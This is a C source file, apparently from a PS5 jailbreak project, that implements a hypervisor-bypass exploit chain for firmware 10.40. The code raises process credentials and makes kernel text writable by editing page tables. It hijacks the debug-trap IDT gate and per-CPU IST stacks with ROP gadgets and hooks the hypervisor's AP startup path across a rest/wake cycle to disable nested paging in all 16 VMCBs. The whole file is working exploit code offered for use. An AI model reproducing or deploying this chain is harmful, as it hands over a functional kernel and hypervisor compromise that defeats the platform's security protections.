/*
 * resume_hook_1040.c — PS5 10.40 (0x10400007) regular-retail carrier.
 *
 * Firmware dispatch keeps the 11.40 tiered extended strike untouched and
 * adds a proven-NP-only 10.40 path:
 *   - carrier/IST layout follows the 10.40 byepervisor port (hv_1060.c)
 *   - VMCB identity/validation/16-of-16 readback follows the proven 10.40
 *     byepervisor loader (AP payload NP-only mode)
 *   - no TIER 1/2/3 intercept or IOPM/MSRPM changes are made on 10.40
 *
 * Not hardware-validated in this tree; requires cold boot + one rest/wake
 * cycle like the 11.40 path.  Pro units are refused (untested on 10.40).
 */
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>

#include <ps5/kernel.h>

#include "resume_hook_1040.h"
#include "kdlsym.h"
#include "khook.h"
#include "paging.h"
#include "util.h"

#define NCPU                16
#define AP_PA               0x3ffff000ULL
#define CAVE_ORACLE         0x440ULL
#define CAVE_FALLBACK       0x1400ULL
#define CAVE_SOURCE         0x2800ULL
#define CAVE_SAVE           0x3000ULL
#define CAVE_STASH          0x3400ULL
#define SAVE_STATE          0x00ULL
#define SAVE_GATE_LO        0x08ULL
#define SAVE_GATE_HI        0x10ULL
#define SAVE_ISTS           0x18ULL
#define TSS_STRIDE          0x68ULL
#define TSS_IST6_OFF        0x4cULL /* 0x24 + (6-1)*8 */
#define TSS_SLOT(base, cpu) ((base) + (uint64_t)(cpu) * TSS_STRIDE + TSS_IST6_OFF)

#define MARK_ENTERED        0x454e544552454431ULL /* "ENTERED1" */
#define MARK_DONE           0x444f4e452d415031ULL /* "DONE-AP1" */
#define MODE_STRIKE         0x31454b4952545356ULL /* "VSTRIKE1" */
#define CHAIN_MARK          0x434841494e2d3031ULL /* "CHAIN-01" */
#define AP_MODE_1040        0x313430312d504142ULL /* "BAP-1041" */
#define STATE_ARMED_1040    0x313034304d524148ULL /* "HARM0401" */

#define VMCB_INTERCEPT_CR   0x00
#define VMCB_INTERCEPT_V4   0x10
#define VMCB_IOPM_BASE_PA   0x40
#define VMCB_ASID           0x58
#define VMCB_NESTED_CTRL    0x90
#define VMCB_NESTED_CR3     0xB0
#define VMCB_CLEAN          0xC0
#define SCAN_LO             0x62a00000ULL
#define SCAN_HI             0x63800000ULL
#define SCAN_STEP           0x1000ULL

/* Same calls the proven 10.40 byepervisor loader uses to enter rest. */
int sceKernelOpenEventFlag(void *, const char *);
int sceKernelNotifySystemSuspendStart(void);
int sceKernelSetEventFlag(void *, int);
int sceKernelCloseEventFlag(void *);

static int readk(uint64_t va, void *out, size_t len)
{
  return kernel_copyout(va, out, len);
}

static int writek(uint64_t va, const void *in, size_t len)
{
  return kernel_copyin(in, va, len);
}

static int readq(uint64_t va, uint64_t *out)
{
  return readk(va, out, sizeof(*out));
}

static int writeq(uint64_t va, uint64_t value)
{
  return writek(va, &value, sizeof(value));
}

static int checked_write(uint64_t va, const void *data, size_t len)
{
  uint8_t verify[0x400];
  while (len) {
    size_t n = len > sizeof(verify) ? sizeof(verify) : len;
    if (writek(va, data, n) || readk(va, verify, n) ||
        memcmp(verify, data, n))
      return -1;
    va += n;
    data = (const uint8_t *)data + n;
    len -= n;
  }
  return 0;
}

static int checked_q(uint64_t va, uint64_t value)
{
  uint64_t actual;
  return writeq(va, value) || readq(va, &actual) || actual != value ? -1 : 0;
}

static void enter_rest_1040(void)
{
  void *event = NULL;
  int r1 = sceKernelOpenEventFlag(&event, "SceSystemStateMgrStatus");
  int r2 = sceKernelNotifySystemSuspendStart();
  int r3 = sceKernelSetEventFlag(event, 0x400);
  int r4 = sceKernelCloseEventFlag(event);
  printf("[10.40] enter_rest: open=%d notify=%d set=%d close=%d\n",
         r1, r2, r3, r4);
}

/* Walk the live kernel CR3 and make the AP carrier page executable. */
static int make_ap_executable(uint64_t cr3, uint64_t dmap)
{
  uint64_t table = cr3;
  const uint64_t va = dmap + AP_PA;
  for (int level = 0; level < 4; ++level) {
    uint64_t entry, addr = dmap + (table & 0x000ffffffffff000ULL) +
                           (((va >> (39 - level * 9)) & 0x1ff) * 8);
    if (readq(addr, &entry) || !(entry & 1))
      return -1;
    if (entry & (1ULL << 63)) {
      entry &= ~(1ULL << 63);
      if (checked_q(addr, entry))
        return -1;
    }
    if ((level == 1 || level == 2) && (entry & 0x80))
      return 0;
    if (level == 3)
      return 0;
    table = entry;
  }
  return -1;
}

/* Clear XOTEXT (bit 58) and set RW (bit 1) on leaf kernel-text PDE/PTE. */
static int enable_kernel_text_writes(uint64_t cr3, uint64_t dmap)
{
  const uint64_t end = KERNEL_ADDRESS_DATA_BASE;
  uint64_t va = ktext(0);

  if (!va || end <= va)
    return -1;

  while (va < end) {
    uint64_t entry, table = cr3;
    for (int level = 0; level < 2; ++level) {
      uint64_t entry_addr =
          dmap + (table & 0x000ffffffffff000ULL) +
          (((va >> (39 - level * 9)) & 0x1ff) * 8);
      if (readq(entry_addr, &entry) || !(entry & 1) ||
          (level == 1 && (entry & 0x80)))
        return -1;
      table = entry;
    }

    uint64_t pde_addr =
        dmap + (table & 0x000ffffffffff000ULL) +
        (((va >> 21) & 0x1ff) * 8);
    uint64_t pde;
    if (readq(pde_addr, &pde) || !(pde & 1))
      return -1;

    uint64_t writable_pde = pde;
    CLEAR_PDE_BIT(writable_pde, XOTEXT);
    SET_PDE_BIT(writable_pde, RW);
    if (writable_pde != pde && checked_q(pde_addr, writable_pde))
      return -1;

    uint64_t region_end = (va + 0x200000) & ~0x1fffffULL;
    if (region_end > end)
      region_end = end;
    if (pde & 0x80) {
      va = region_end;
      continue;
    }

    uint64_t pt = pde & 0x000ffffffffff000ULL;
    while (va < region_end) {
      uint64_t pte_addr = dmap + pt + (((va >> 12) & 0x1ff) * 8);
      uint64_t pte;
      if (readq(pte_addr, &pte) || !(pte & 1))
        return -1;
      uint64_t writable_pte = pte;
      CLEAR_PDE_BIT(writable_pte, XOTEXT);
      SET_PDE_BIT(writable_pte, RW);
      if (writable_pte != pte && checked_q(pte_addr, writable_pte))
        return -1;
      va += 0x1000;
    }
  }
  return 0;
}

static int restore_ists(uint64_t tss, const uint64_t saved[NCPU])
{
  int failed = 0;
  for (int i = 0; i < NCPU; ++i)
    failed |= writeq(TSS_SLOT(tss, i), saved[i]) != 0;
  for (int i = 0; i < NCPU; ++i) {
    uint64_t actual;
    failed |= readq(TSS_SLOT(tss, i), &actual) != 0 || actual != saved[i];
  }
  return failed ? -1 : 0;
}

static int validate_tss(uint64_t tss, int db_ist, uint64_t saved[NCPU])
{
  uint64_t rsp[NCPU], db_stack[NCPU];
  if (db_ist < 1 || db_ist > 7)
    return -1;
  for (int cpu = 0; cpu < NCPU; ++cpu) {
    uint64_t base = tss + (uint64_t)cpu * TSS_STRIDE;
    if (readq(base + 4, &rsp[cpu]) ||
        readq(base + 0x24 + (db_ist - 1) * 8, &db_stack[cpu]) ||
        readq(TSS_SLOT(tss, cpu), &saved[cpu]) ||
        (rsp[cpu] >> 47) != 0x1ffff || !db_stack[cpu] || saved[cpu])
      return -1;
    for (int prior = 0; prior < cpu; ++prior)
      if (rsp[cpu] == rsp[prior] || db_stack[cpu] == db_stack[prior])
        return -1;
  }
  return 0;
}

static int stage_fallbacks(uint64_t cave)
{
  for (int cpu = 1; cpu < NCPU; ++cpu) {
    uint64_t va = cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100;
    uint8_t chain[0x100] = {0};
    uint64_t iret = kgadget(KERNEL_GADGET_IRETQ);
    uint64_t pop_rsp = kgadget(KERNEL_GADGET_POP_RSP);
    uint64_t trampoline = va + 0x20;
    if (!iret || !pop_rsp)
      return -1;
    memcpy(chain + 0x20, &iret, 8);
    memcpy(chain + 0x50, &pop_rsp, 8);
    memcpy(chain + 0x58, &trampoline, 8);
    if (checked_write(va, chain, sizeof(chain)))
      return -1;
  }
  return 0;
}

static int check_results(uint64_t cave, uint64_t tss,
                         const uint64_t saved[NCPU], uint64_t gate_lo,
                         uint64_t gate_hi)
{
  uint64_t result[8], detail[10], gate[2];
  if (readk(cave + CAVE_ORACLE, result, sizeof(result)))
    return -1;
  if (result[3] != MARK_DONE)
    return 0; /* not yet resumed / AP still executing */
  if (readk(cave + CAVE_STASH, detail, sizeof(detail)) ||
      readk(kdlsym(KERNEL_SYM_IDT_ARRAY) + 16, gate, sizeof(gate)))
    return -1;
  /* A failed AP scan still requires IST cleanup.  Never restore until the
   * original #DB gate is back, otherwise ordinary debug traps may fault. */
  if (gate[0] != gate_lo || gate[1] != gate_hi)
    return -2;
  int cleanup_error = restore_ists(tss, saved);
  if (!cleanup_error)
    cleanup_error = checked_q(cave + CAVE_SAVE + SAVE_STATE, 0);
  if (cleanup_error)
    return -3;

  if (result[0] != MARK_ENTERED || result[1] != MODE_STRIKE ||
      result[5] || result[6] != NCPU || result[7] != NCPU ||
      detail[0] || detail[2] != 1 || detail[3] != NCPU ||
      detail[8] != NCPU || detail[9] != NCPU) {
    printf("[10.40] AP failed: error=%lu self_count=%lu targets=%lu "
           "written=%lu verified=%lu\n",
           (unsigned long)detail[0], (unsigned long)detail[2],
           (unsigned long)detail[3], (unsigned long)detail[8],
           (unsigned long)detail[9]);
    return -4;
  }
  printf("[10.40] AP verified: 16/16 VMCBs NP-only (NESTED_CTRL=8)\n");
  notifyf("Byepervisor Reborn Extended 10.40\nAP verified 16/16 VMCBs");
  return 1;
}

static int verify_1040_state(uint64_t asid_hint)
{
  uint32_t live = 0, good = 0, first_bad = 0;

  printf("\n=== VMCB verify (FW 10.40, NP-only) ===\n");
  printf("[v] expected: NESTED_CTRL=0x8, NP cleared, V4.WBINVD(bit9)=0 \n");
  printf("[v] scan PA 0x%lx..0x%lx via dmap 0x%lx\n",
         (unsigned long)SCAN_LO, (unsigned long)SCAN_HI,
         (unsigned long)kdldmap(0));

  for (uint64_t pa = SCAN_LO; pa < SCAN_HI; pa += SCAN_STEP) {
    uint64_t p = kdldmap(pa);
    uint64_t nctl = kread64(p + VMCB_NESTED_CTRL);
    uint32_t cr = kread32(p + VMCB_INTERCEPT_CR);
    uint32_t v4 = kread32(p + VMCB_INTERCEPT_V4);
    uint64_t ncr3 = kread64(p + VMCB_NESTED_CR3);
    uint64_t iopm = kread64(p + VMCB_IOPM_BASE_PA);
    uint32_t asid = kread32(p + VMCB_ASID);

    if (!(nctl == 9 || nctl == 8 || nctl == 0))
      continue;
    if (asid == 0 || asid >= 16)
      continue;
    /* The 10.40 VMCB window contains another 16-entry VMCB bank with a
     * different ASID (observed live: ASID=2, nctl=9 at PA 0x62a2e000..).
     * Only the target guest ASID (asid_hint from the AP result) is ours. */
    if (asid_hint && asid != asid_hint)
      continue;
    if ((ncr3 & 0xfff) != 0 || ncr3 < SCAN_LO || ncr3 >= SCAN_HI)
      continue;
    if ((iopm & 0xfff) != 0 || iopm < SCAN_LO || iopm >= SCAN_HI)
      continue;
    live++;

    int ok = (nctl == 8) && ((v4 & (1u << 9)) == 0);
    if (ok) {
      good++;
    } else if (first_bad == 0) {
      first_bad = (uint32_t)pa;
      printf("[v] BAD @ pa=0x%08x asid=%u nctl=0x%lx cr=0x%x v4=0x%x\n",
             (uint32_t)pa, asid, (unsigned long)nctl, cr, v4);
    }
  }

  printf("[v] live VMCBs: %u    NP-only matching: %u\n", live, good);
  if (live == NCPU && good == NCPU) {
    printf("[v] ==== ALL OK (16/16 VMCBs NP-only) ====\n");
    return 0;
  }
  printf("[v] ==== NOT OK (%u/%u VMCBs NP-only, first bad @ 0x%x) ====\n",
         good, live, first_bad);
  return 1;
}

int resume_hook_1040_run(uint64_t cave, uint64_t hv_base_pa,
                         const uint8_t *payload, size_t payload_len)
{
  uint64_t idt = kdlsym(KERNEL_SYM_IDT_ARRAY);
  uint64_t tss = kdlsym(KERNEL_SYM_COMMON_TSS);
  uint64_t oracle = cave + CAVE_ORACLE;
  uint64_t state, gate[2], saved[NCPU];
  uint64_t proc, vmspace, pmap, pml4, cr3, dmap;
  int db_ist, r, rollback_error;

  if (kernel_get_fw_version() != 0x10400007U ||
      sceKernelGetMainSocId() == 0x840fd0 ||
      !cave || !tss || !idt || !payload || !payload_len ||
      payload_len > 0x800)
    return -1; /* regular retail 10.40 only */

  proc = kernel_get_proc(0);
  if (!proc || readq(proc + KERNEL_OFFSET_PROC_P_VMSPACE, &vmspace) ||
      !vmspace || readq(vmspace + KERNEL_OFFSET_VMSPACE_VM_PMAP, &pmap) ||
      !pmap || readq(pmap + KERNEL_OFFSET_PMAP_PM_PML4, &pml4) ||
      readq(pmap + 0x28, &cr3) || !pml4 || !cr3 || (cr3 & 0xfff) ||
      cr3 >= 0x1000000000ULL || (pml4 >> 48) != 0xffff ||
      ((pml4 - cr3) & 0x3fff))
    return -2;
  dmap = pml4 - cr3;
  kdset_dmap_1040(dmap);
  if (kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL) == 0 ||
      kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR) == 0 ||
      kdlsym(KERNEL_SYM_DATA_CAVE) != cave)
    return -2;

  if (kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL))
    return -3;
  if (pin_to_core(0) || get_cpu_core() != 15)
    return -3;
  if (readk(idt + 16, gate, sizeof(gate)) || !(gate[0] & (1ULL << 47)))
    return -3;

  if (readq(cave + CAVE_SAVE + SAVE_STATE, &state))
    return -41;
  if (state == STATE_ARMED_1040) {
    /* Previous run armed the hook in this boot: recover saved values. */
    if (readq(cave + CAVE_SAVE + SAVE_GATE_LO, &gate[0]) ||
        readq(cave + CAVE_SAVE + SAVE_GATE_HI, &gate[1]) ||
        readk(cave + CAVE_SAVE + SAVE_ISTS, saved, sizeof(saved)))
      return -42;
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r == 0) {
      printf("[10.40] Previous arm pending; requesting rest mode to complete...\n");
      notifyf("Byepervisor Reborn Extended 10.40\nresume arm pending; entering rest mode");
      enter_rest_1040();
      for (int i = 0; i < 120 && r == 0; ++i) {
        r = check_results(cave, tss, saved, gate[0], gate[1]);
        if (r == 0)
          sceKernelSleep(1);
      }
      if (r == 0) {
        notifyf("Byepervisor Reborn Extended 10.40\nno AP result after 120s; cold reboot required");
        return -18;
      }
    }
    if (r == 1) {
      uint64_t detail[10] = {0};
      readk(cave + CAVE_STASH, detail, sizeof(detail));
      return verify_1040_state(detail[5]) ? -1 : 0;
    }
    return r;
  }
  if (state != 0)
    return -5;

  /* Re-deploy after a completed strike on the same boot: verify live state. */
  {
    uint64_t prev[8] = {0}, detail[10] = {0};
    if (!readk(oracle, prev, sizeof(prev)) &&
        prev[0] == MARK_ENTERED && prev[3] == MARK_DONE &&
        prev[6] == NCPU && prev[7] == NCPU) {
      printf("[+] 10.40 strike already completed in this boot; verifying...\n");
      readk(cave + CAVE_STASH, detail, sizeof(detail));
      return verify_1040_state(detail[5]) ? -1 : 0;
    }
  }

  db_ist = (int)((gate[0] >> 32) & 7);
  if (db_ist < 1 ||
      gate[1] != (kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET) >> 32) ||
      validate_tss(tss, db_ist, saved))
    return -43;

  if (make_ap_executable(cr3, dmap))
    return -6;
  if (enable_kernel_text_writes(cr3, dmap))
    return -17;
  printf("[10.40] kernel text is readable and writable after resume\n");

  {
    uint8_t staged[0x800] = {0};
    memcpy(staged, payload, payload_len);
    if (checked_write(cave + CAVE_SOURCE, staged, 0x400) ||
        checked_write(cave + CAVE_SOURCE + 0x400, staged + 0x400, 0x400) ||
        stage_fallbacks(cave))
      return -7;
  }
  {
    uint8_t zeros[0x80] = {0};
    if (checked_write(oracle, zeros, sizeof(zeros)) ||
        checked_write(cave + CAVE_STASH, zeros, sizeof(zeros)))
      return -8;
  }

  khook_t hook;
  kh_chain_t chain;
  uint8_t chain_buf[0x800];
  if (kh_init(&hook, readk, writek, ktext(0), cave, 6))
    return -9;
  hook.tss_stride = TSS_STRIDE;
  hook.oneshot = 1;
  kh_set_tables(&hook, idt, tss);
  kh_set_core(&hook, 0);
  kh_set_hook_target(&hook, kdlsym(KERNEL_SYM_HV_MP_STARTUP_CALL));
  kh_set_resume_rsi(&hook, dmap + AP_PA);
  kh_set_resume_rdx(&hook, cr3);

  kh_chain_init(&chain, chain_buf, sizeof(chain_buf));
  kh_chain_store(&chain, idt + 16, gate[0]);
  kh_chain_store(&chain, oracle + 0x20, CHAIN_MARK);
  kh_chain_memcpy(&chain, dmap + AP_PA, cave + CAVE_SOURCE, 0x800);
  kh_chain_store(&chain, dmap + AP_PA + 0xf00,
                 kdlsym(KERNEL_SYM_MP_STARTUP_INIT_VECTOR));
  kh_chain_store(&chain, dmap + AP_PA + 0xf08, dmap);
  kh_chain_store(&chain, dmap + AP_PA + 0xf10, oracle);
  kh_chain_store(&chain, dmap + AP_PA + 0xf18, hv_base_pa);
  kh_chain_store(&chain, dmap + AP_PA + 0xf20, cave + CAVE_STASH);
  kh_chain_store(&chain, dmap + AP_PA + 0xf28, dmap + AP_PA);
  kh_chain_store(&chain, dmap + AP_PA + 0xf30, cr3);
  kh_chain_store(&chain, dmap + AP_PA + 0xf38, AP_MODE_1040);
  if (chain.err)
    return -10;

  if (checked_q(cave + CAVE_SAVE + SAVE_GATE_LO, gate[0]) ||
      checked_q(cave + CAVE_SAVE + SAVE_GATE_HI, gate[1]))
    return -10;
  for (int i = 0; i < NCPU; ++i)
    if (checked_q(cave + CAVE_SAVE + SAVE_ISTS + (uint64_t)i * 8, saved[i]))
      return -10;
  if (checked_q(cave + CAVE_SAVE + SAVE_STATE, 0))
    return -10;

  for (int cpu = 1; cpu < NCPU; ++cpu) {
    if (checked_q(TSS_SLOT(tss, cpu),
                  cave + CAVE_FALLBACK + (uint64_t)(cpu - 1) * 0x100 + 0x50)) {
      r = -11;
      goto rollback;
    }
  }

  r = kh_install(&hook, &chain);
  if (r) {
    r = -12;
    goto rollback;
  }
  kh_trigger(&hook);

  {
    uint64_t pivot = kgadget(KERNEL_GADGET_PIVOT_ADD_RSP28_RET);
    uint64_t expected_gate = (pivot & 0xffff) | (gate[0] & 0xffff0000ULL) |
                             (6ULL << 32) | (0x8eULL << 40) |
                             (((pivot >> 16) & 0xffff) << 48);
    uint64_t armed_gate = 0, armed_ist = 0;
    if (readq(idt + 16, &armed_gate) ||
        readq(TSS_SLOT(tss, 0), &armed_ist)) {
      r = -14;
      goto rollback;
    }
    if (armed_gate != expected_gate || armed_ist != cave + 0x240) {
      if (armed_gate != gate[0] || restore_ists(tss, saved) ||
          checked_q(cave + CAVE_SAVE + SAVE_STATE, 0)) {
        notifyf("Byepervisor Reborn Extended 10.40\ngate/IST mismatch; cold reboot required");
        return -15;
      }
      return -16;
    }
  }
  if (checked_q(cave + CAVE_SAVE + SAVE_STATE, STATE_ARMED_1040)) {
    r = -17;
    goto rollback;
  }

  printf("[10.40] Resume hook armed (16 isolated IST6 paths)\n");
  notifyf("Byepervisor Reborn Extended 10.40\nNP-only strike armed; rest mode in 3s");
  sleep(3);
  enter_rest_1040();

  for (int waited = 0; waited < 120; ++waited) {
    r = check_results(cave, tss, saved, gate[0], gate[1]);
    if (r) {
      if (r == 1) {
        uint64_t detail[10] = {0};
        readk(cave + CAVE_STASH, detail, sizeof(detail));
        if (verify_1040_state(detail[5]) == 0) {
          printf("[+] ==== STRIKE ALL OK (10.40 NP-only, 16/16 VMCBs) ====\n");
          notifyf("Byepervisor Reborn Extended 10.40\nStrike ALL OK 16/16 VMCBs");
          return 0;
        }
        notifyf("Byepervisor Reborn Extended 10.40\nStrike verify NOT OK");
        return -1;
      }
      return r;
    }
    sceKernelSleep(1);
  }
  notifyf("Byepervisor Reborn Extended 10.40\nno AP result after 120s; cold reboot required");
  return -18;

rollback:
  /* kh_install may have changed either half of the gate before reporting
   * failure.  Restore the original gate before clearing fallback ISTs. */
  rollback_error = checked_q(idt + 24, gate[1]);
  rollback_error |= checked_q(idt + 16, gate[0]);
  rollback_error |= restore_ists(tss, saved);
  rollback_error |= checked_q(cave + CAVE_SAVE + SAVE_STATE, 0);
  if (rollback_error) {
    notifyf("Byepervisor Reborn Extended 10.40\nhook rollback failed; cold reboot required");
    return -13;
  }
  return r;
}
